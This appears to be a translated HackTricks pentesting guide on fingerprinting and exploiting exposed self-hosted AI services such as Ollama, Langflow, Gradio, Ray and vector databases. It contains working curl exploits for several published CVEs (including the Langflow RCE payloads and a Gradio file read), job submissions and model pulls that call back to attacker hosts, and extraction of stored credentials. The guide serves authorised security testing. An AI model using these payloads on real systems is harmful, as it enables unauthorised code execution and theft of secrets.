# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>Izložene samostalno hostovane AI usluge

{{#include ../banners/hacktricks-training.md}}

Timovi koji razvijaju AI funkcije često pokreću sopstvene izvršioce modela, alate za izradu agenata, demo korisničke interfejse, računske klastere i vektorske baze podataka. Mnogi od ovih alata osmišljeni su za laptop ili zatvorenu laboratorijsku mrežu, pa **podrazumevano nemaju autentifikaciju** ili se isporučuju sa omogućenim prečicama za autentifikaciju. Kada napadač može da pristupi takvoj usluzi, posledice obično spadaju u jednu od sledećih grupa:

- Besplatno korišćenje GPU-ova i modela, kao i krađa privatnih modela.
- Curenje promptova, dokumenata i embeddinga.
- Curenje tajni iz okruženja procesa (ključevi za LLM provajdere, akreditivi za cloud).
- Izvršavanje koda, jer neki od ovih API-ja pokreću kod **kao funkciju**.

Ова страница описује како да пронађете ове услуге и шта да тестирате код сваког типа API-ја. За ојачавање безбедности самостално хостованог inference сервера и цурење llama.cpp `/slots`, погледајте [ојачавање безбедности самостално хостованог LLM inference-а](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints). За злонамерне датотеке модела погледајте [AI Models RCE](AI-Models-RCE.md).

## <span class="translation-source-anchor" id="fingerprinting"></span>Prepoznavanje otiska

Pošaljite ove zahteve bez akreditiva. JSON odgovor sa očekivanim poljima identifikuje proizvod, a često i verziju, što vam govori koje od provera u nastavku treba primeniti. Portovi su dokumentovane podrazumevane vrednosti ili portovi koji se koriste u zvaničnim primerima za pokretanje primera.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| Proizvod | Uobičajeni port | Zahtev bez autentifikacije | Šta ga identifikuje |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | JSON sa verzijom, lista lokalnih modela |
| Langflow | 7860 | `GET /api/v1/version` | JSON sa verzijom Langflow-a |
| Gradio | 7860 | `GET /config` | Konfiguracija aplikacije sa verzijom Gradia i ID-jevima komponenti |
| Ray kontrolna tabla | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, lista poslatih poslova |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | Vrednost otkucaja srca, verzija Chromе |
| Qdrant | 6333 | `GET /`, `GET /collections` | Verzija Qdrant-a, lista kolekcija |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Verzija Weaviate-a, klase |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | Lista kolekcija ili greška pri autentifikaciji |

Ove usluge se često objavljuju i iza obrnutog proksija, pod prefiksom putanje (na primer `/ollama/` ili `/ray/`), zato ponovite zahteve pod svakim prefiksom pronađenim u JavaScript paketima ili API dokumentaciji.

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>API-ji za zaključivanje i upravljanje modelima bez autentifikacije

Okruženja za pokretanje modela obično izlažu jedan REST API koji objedinjuje rute za zaključivanje i administrativne rute. Ollama je dobar primer. Nema ugrađenu autentifikaciju i podrazumevano se vezuje za `127.0.0.1:11434`, dok `OLLAMA_HOST` menja adresu za vezivanje.<sup>[[1]](#references)[[15]](#references)</sup> Zvanična Docker slika postavlja `OLLAMA_HOST=0.0.0.0:11434` unutar kontejnera, deklariše `EXPOSE 11434` i nema `USER` instrukciju, tako da server u kontejneru radi kao root.<sup>[[16]](#references)</sup> `EXPOSE` ne objavljuje port na hostu, pa dostupnost sa hosta zavisi od načina postavljanja. Dokumentovane komande `docker run` koriste `-p 11434:11434`, a Docker objavljuje takvo mapiranje na svim mrežnim interfejsima hosta, osim ako nije navedena IP adresa hosta.<sup>[[17]](#references)[[18]](#references)</sup>

Šta napadač dobija od svake grupe ruta:<sup>[[2]](#references)</sup>

| Rute | Posledice kada nema autentifikacije |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | Spisak lokalnih i učitanih modela, uključujući privatne prilagođene modele |
| `POST /api/show` | Detalji modela, uključujući Modelfile, šablon i **sistemski upit** |
| `POST /api/generate`, `/api/chat`, `/api/embed` | Besplatno zaključivanje na hardveru žrtve |
| `POST /api/pull`, `/api/push` | Naterati server da preuzima sa registra koji je izabrao napadač ili da na njega otpremi model |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | Kreiranje, prepisivanje ili brisanje modela |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

Spisak modela vraćen bez akreditiva već dokazuje da je sistem izložen. Prilagođeni modeli često sadrže interni sistemski prompt u `/api/show`. Povlačenje sa vašeg hosta potvrđuje da server preuzima manifeste iz registara koje odabere napadač. `/api/push` ka vašem registru pretvara izloženost u krađu modela. Nemojte pozivati rute za kreiranje ili brisanje na stvarnim ciljevima.

Povlačenje iz registara takođe predstavlja površinu za napade na parser, jer server skladišti blobove koristeći vrednosti iz udaljenog manifesta. U slučaju ranjivosti Probllama (CVE-2024-37032, ispravljena u Ollama 0.1.34), vrednost manifesta `digest` korišćena je kao naziv datoteke bez validacije. Zlonamerni registar je stoga mogao da upisuje datoteke izvan direktorijuma blobova pomoću nizova `../`. Slanjem podmetnutog manifesta čiji je sažetak ukazivao na lokalnu datoteku, ta datoteka je procurela do registra napadača. Wiz je postigao RCE u Dockeru, gde server radi kao root, tako što je upisao deljenu biblioteku i dodao je u `/etc/ld.so.preload`, a zatim pozvao `/api/chat` kako bi je učitao novi proces.<sup>[[15]](#references)</sup> Kada izvršno okruženje može da povlači sadržaj iz proizvoljnih registara, proverite kako pretvara polja manifesta u putanje.

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>API-ji koji su po dizajnu namenjeni izvršavanju koda

Povezano: [nadjačavanja koda toka rada za svaki zahtev u Flowise-u](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise).

### <span class="translation-source-anchor" id="job-submission-apis"></span>API-ji za slanje poslova

Okviri za distribuirano računanje tretiraju izvršavanje koda kao svoju glavnu funkciju. Ray Jobs API na portu kontrolne table (8265) prihvata ljuskinu komandu `entrypoint` i pokreće je na klasteru.<sup>[[19]](#references)</sup> Istraživanje Oligo ShadowRay navodi da Jobs API nema autorizaciju i da se kontrolna tabla povezuje na `0.0.0.0`. Povezana ranjivost CVE-2023-48022 je sporna, jer se očekuje da Ray radi samo unutar kontrolisane mreže.<sup>[[20]](#references)</sup> Ray je u verziji 2.52.0 dodao opcionu autentifikaciju tokenom (`RAY_AUTH_MODE=token`). Ray 2.59 je podrazumevano uključuje za lokalne klastere pokrenute pomoću `ray.init()`; komanda `ray start --head` i dalje može da se pokrene bez autentifikacije ako dostupan token ne postoji. Ray dokumentuje šire uvođenje podrazumevane autentifikacije za verziju 2.61, zato proverite primenjenu verziju i način pokretanja, umesto da pretpostavljate da je kontrolna tabla otvorena.<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

Kontrolne table ove vrste imaju i pomoćne rute koje vredi proveriti u starijim verzijama. Pre verzije Ray 2.8.1, ruta `/log_proxy?url=` preuzimala je bilo koji HTTP(S) URL (SSRF do metapodataka u oblaku), a ruta `/api/v0/logs/file` prihvatala je proizvoljnu putanju `filename`; nijedna nije zahtevala autentifikaciju.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>Krajnje tačke za „validaciju“ koda koje izvršavaju definicije funkcija

Alati za izradu agenata koji prihvataju prilagođene Python komponente ponekad „validiraju“ kod tako što ga raščlanjuju pomoću `ast` i izvršavaju samo definicije funkcija pomoću `exec()`. To nije bezbedno. Python evaluira **dekoratore i podrazumevane vrednosti argumenata prilikom definisanja funkcije**, pa se kod smešten na tim mestima izvršava čak i ako se telo funkcije nikada ne pokrene. Langflow-ov `POST /api/v1/validate/code` radio je na ovaj način i nije zahtevao autentifikaciju pre verzije 1.3.0 (CVE-2025-3248). Izazivanje izuzetka koji sadrži izlaz komande dovodi do toga da krajnja tačka vrati izlaz u odgovoru:<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

Proverite da li svaka krajnja tačka koja kompajlira, lint-uje ili „proverava“ korisnički kod koristi ovaj obrazac; kao dokaz prednost dajte DNS povratnom pozivu.

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>Oporavak šifrovanih Langflow promenljivih

Nakon sticanja mogućnosti izvršavanja koda u Langflow procesu, potražite njegovu bazu podataka i tajnu instance u `LANGFLOW_SECRET_KEY` ili generisanoj datoteci `secret_key`.<sup>[[34]](#references)[[37]](#references)</sup> Datoteka pronađena je na putanji `/app/data/.cache/langflow/secret_key` u jednom prijavljenom kontejneru, ali obe putanje zavise od načina postavljanja.<sup>[[34]](#references)</sup> Langflow šifruje redove tipa `Credential` u svojoj tabeli `variable` pomoću Fernet-a.<sup>[[34]](#references)[[36]](#references)</sup> Upitajte te redove i upotrebite `user_id` da biste utvrdili kome pripada svaka sačuvana tajna.<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

Koristite pomoćnu funkciju za dešifrovanje iz instaliranog izdanja Langflow-a umesto da tajnu instance direktno prosleđujete Fernet-u.<sup>[[34]](#references)[[35]](#references)</sup> Do verzije 1.10.0, kratke tajne (kraće od 32 znaka) stvarale su Fernet ključ pomoću Python modula `random` sa fiksnim početnim stanjem. Od verzije 1.10.1, novi postupak šifrovanja izvodi ključ pomoću SHA-256, dok funkcija `get_fernet_for_decryption()` i dalje može da pročita starije šifrovane podatke koristeći rezervnu opciju sa nasleđenim ključem.<sup>[[34]](#references)[[35]](#references)</sup> Duže tajne koriste zaseban postupak dopune base64 zapisa, pa ispravan način izvođenja ključa zavisi i od njegove dužine i od izdanja.<sup>[[34]](#references)[[35]](#references)</sup> Za nastavak pristupa iz istog kontejnera, pogledajte [izlaganje utičnice za vreme izvršavanja](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) i [metapodatke instance u oblaku](../linux-hardening/post-exploitation/cloud-instance-metadata.md).

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>Rute za automatsku prijavu i podrazumevani superkorisnički token

Alati za jednog korisnika često dolaze sa prečicom koja svakog posetioca prijavljuje kao administratora. U Langflow-u, kada je `AUTO_LOGIN` omogućen, `GET /api/v1/auto_login` vraća tokene podrazumevanog superkorisnika bilo kom pozivaocu. Kada je onemogućen, ruta odgovara sa `Auto login is disabled.`.<sup>[[23]](#references)</sup> Langflow OSS 1.0.0 do 1.10.0 podrazumevano ga je omogućavao (CVE-2026-9103). Kombinovanje ove rute sa prethodno pomenutom rutom za proveru koda koja zahteva autentifikaciju ponovo omogućava RCE bez autentifikacije (CVE-2026-9198, prijavio Harish Kolla).<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> Trenutni zvanični paketi izdanja i Docker slike onemogućavaju automatsku prijavu i zahtevaju lozinku superkorisnika, ali razvojne grane je i dalje omogućavaju.<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

Čak i bez izvršavanja koda, superkorisnički token omogućava pristup svim tokovima i sačuvanim akreditivima provajdera. Za povezanu proveru preduslova u automatizovanom testiranju pogledajte [Web Black-Box AI Pentester Bots](Web-Black-Box-AI-Pentester-Bots.md).

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>Rute za posluživanje datoteka i RPC u demonstracionim ML korisničkim interfejsima

ML demonstracioni okviri poslužuju otpremljene i generisane datoteke putem generičke rute i omogućavaju frontend-u da poziva pomoćne funkcije komponenti na serveru. Gradio za to izlaže `/config`, `/upload` i `/file=<path>`.<sup>[[5]](#references)</sup> Dva obrasca vredi testirati u svakom sličnom okviru:

- **Prolazak iz poddirektorijuma za otpremanje:** ako ruta za datoteke samo proverava da li putanja počinje unutar privremene fascikle, otpremite datoteku da biste napravili poddirektorijum, a zatim izađite iz njega pomoću `../` ili `%2e%2e%2f`. Gradio 4.0 do 4.10 (CVE-2023-51449) bio je ranjiv na ovaj način.<sup>[[26]](#references)[[27]](#references)</sup> Pošaljite zahtev pomoću `curl --path-as-is` kako klijent ne bi normalizovao putanju.
- **Proizvoljno pozivanje metoda:** krajnja tačka koja sa korisničkim unosom poziva `getattr(component, fn_name)` omogućava napadaču da pozove interne pomoćne funkcije. Pre verzije 4.13.0, Gradiov `/component_server` radio je to. U verzijama 4.3 do 4.12, `move_resource_to_block_cache` je kopirao bilo koju lokalnu datoteku u keš, odakle je mogla da se preuzme putem `/file=`. U verzijama 3.47 do 3.50.2, druge pomoćne funkcije omogućavale su čitanje datoteka i SSRF sa čitanjem celog sadržaja.<sup>[[26]](#references)[[28]](#references)</sup> Ispravljen server odgovara sa `Function not found.` za pomoćne funkcije koje nisu označene kao serverske funkcije.<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

Na Hugging Face Spaces, tajne Space-a su promenljive okruženja, pa je `/proc/self/environ` najvrednija datoteka. Horizon3 ju je pročitao pomoću HTTP zaglavlja `Range`.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>Vektorske baze podataka koje koristi RAG

RAG čuva delove originalnih dokumenata, njihove embeddings i metapodatke u vektorskoj bazi podataka, a asistent stavlja najbolje rezultate u svoj prompt. Pristup za čitanje zato otkriva **običan tekst privatnih dokumenata**. Pristup za pisanje omogućava napadaču da ubaci delove teksta koji će kasnije biti preuzeti u promptove drugih korisnika, što predstavlja trajnu indirektnu prompt injekciju (pogledajte [AI Prompts](AI-Prompts.md#third-party-or-indirect-prompt-injection)).

Za vektorske baze podataka koje sami hostujete, proverite da li je podešena autentifikacija ili omogućen anonimni pristup:

- **Qdrant**: instance koje sami postavite osluškuju na svim interfejsima bez autentifikacije. Kada je podešen, ključ se navodi u zaglavlju `api-key` ili kao `Authorization: Bearer`. Mogu postojati ključevi samo za čitanje i ključevi ograničeni na pojedinačne kolekcije.<sup>[[11]](#references)</sup>
- **Chroma**: autentifikacija je podrazumevano onemogućena. Token autentifikacija koristi `Authorization` ili `X-Chroma-Token`.<sup>[[29]](#references)</sup>
- **Weaviate**: zahtevi bez akreditiva autentifikuju se kao `user: anonymous` kada je omogućen anonimni pristup i dobijaju sve dozvole koje taj korisnik ima.<sup>[[30]](#references)</sup>
- **Milvus**: autentifikacija je isključena osim ako je `common.security.authorizationEnabled` postavljeno na `true`. Kada je uključena, podrazumevani korisnik `root` ima lozinku `Milvus`, a format tokena je `username:password`.<sup>[[31]](#references)[[14]](#references)</sup>

Odgovor koji sadrži privatne podatke bez akreditiva ukazuje na izloženost. Ako je autentifikacija omogućena, nepromenjeni podrazumevani nalog procenite zasebno:<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

Proverite da li sadržaji zahteva sadrže tekst dokumenta, korisničke identifikatore ili nazive zakupaca. Da biste pokazali mogućnost upisa bez narušavanja produkcionih podataka, napravite i odmah obrišite praznu kolekciju sa jasno prepoznatljivim nazivom, i to samo ako opseg testiranja to dozvoljava.

Autentifikacija na ovim serverima može da se obavi i prekasno. U Chroma Python FastAPI serveru (od verzije 1.0.0 do najmanje 1.5.8, CVE-2026-45829), ruta za kreiranje kolekcije napravila je funkciju za ugrađivanje koju je dostavio klijent pre provere autentifikacije. Konfiguracija koja je upućivala na Hugging Face model pod kontrolom napadača, uz `trust_remote_code: true`, izvršila je kod napadača čak i kada je zahtev odbijen. Rust frontend nije bio pogođen.<sup>[[32]](#references)</sup> Kada zahtev sadrži konfiguraciju modela ili dodatka, testirajte ga bez akreditiva i pratite da li dolazi do odlaznog preuzimanja sa vašeg repozitorijuma modela.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Ollama česta pitanja](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Ollama API dokumentacija](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [Datoteka README za Langflow](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Izvorni kod Langflowa – API v1 krajnje tačke](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Izvorni kod Gradia – routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Izvorni kod Gradia – http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Izvorni kod Raya – job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox – Ray, verzije 2.6.3, 2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Izvorni kod Chroma – podrazumevane vrednosti Python klijenta](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Izvorni kod Chroma – FastAPI serverske rute](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant – bezbednost](https://qdrant.tech/documentation/security/)
- [12] [Qdrant OpenAPI specifikacija](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Weaviate OpenAPI specifikacija](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus – povezivanje sa Milvus serverom](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz – Probllama: ranjivost udaljenog izvršavanja koda u Ollami (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Ollama Dockerfile](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Ollama Docker dokumentacija](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [REST API za Ray zadatke](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo – ShadowRay: prva poznata kampanja napada usmerena na AI radna opterećenja, iskorišćena u stvarnim napadima](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Autentifikacija tokenom Ray](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai – Nebezbedno pri bilo kojoj brzini: zloupotreba Python funkcije Exec za neautentifikovano udaljeno izvršavanje koda u Langflow AI-ju](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Izvorni kod Langflow-a – ruter za prijavu](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD – CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD – CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai – Iskorišćavanje ranjivosti za čitanje datoteka u Gradio-u radi krađe tajni iz Hugging Face Spaces-a](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Bezbednosno obaveštenje za Gradio GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [Ispravka za Gradio, komit za `/component_server`](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Chroma Cookbook – autentifikacija izvorna za Chroma](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate – autentifikacija](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus – autentifikacija korisničkog pristupa](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer – ChromaToast dostupan pre autentifikacije](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [Bezbednosno obaveštenje IBM-a – neautentifikovano udaljeno izvršavanje koda zaobilaženjem automatske prijave i provere koda (CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Obaveštenje za Langflow — slaba derivacija Fernet ključa i oporavak akreditiva](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Izvorni kod za derivaciju ključa za autentifikaciju i dešifrovanje u Langflow-u](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Izvor za skladištenje promenljivih u Langflow-u](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck — isti napadač, druga vrata](https://www.vulncheck.com/blog/microsoft-secret-hunter)
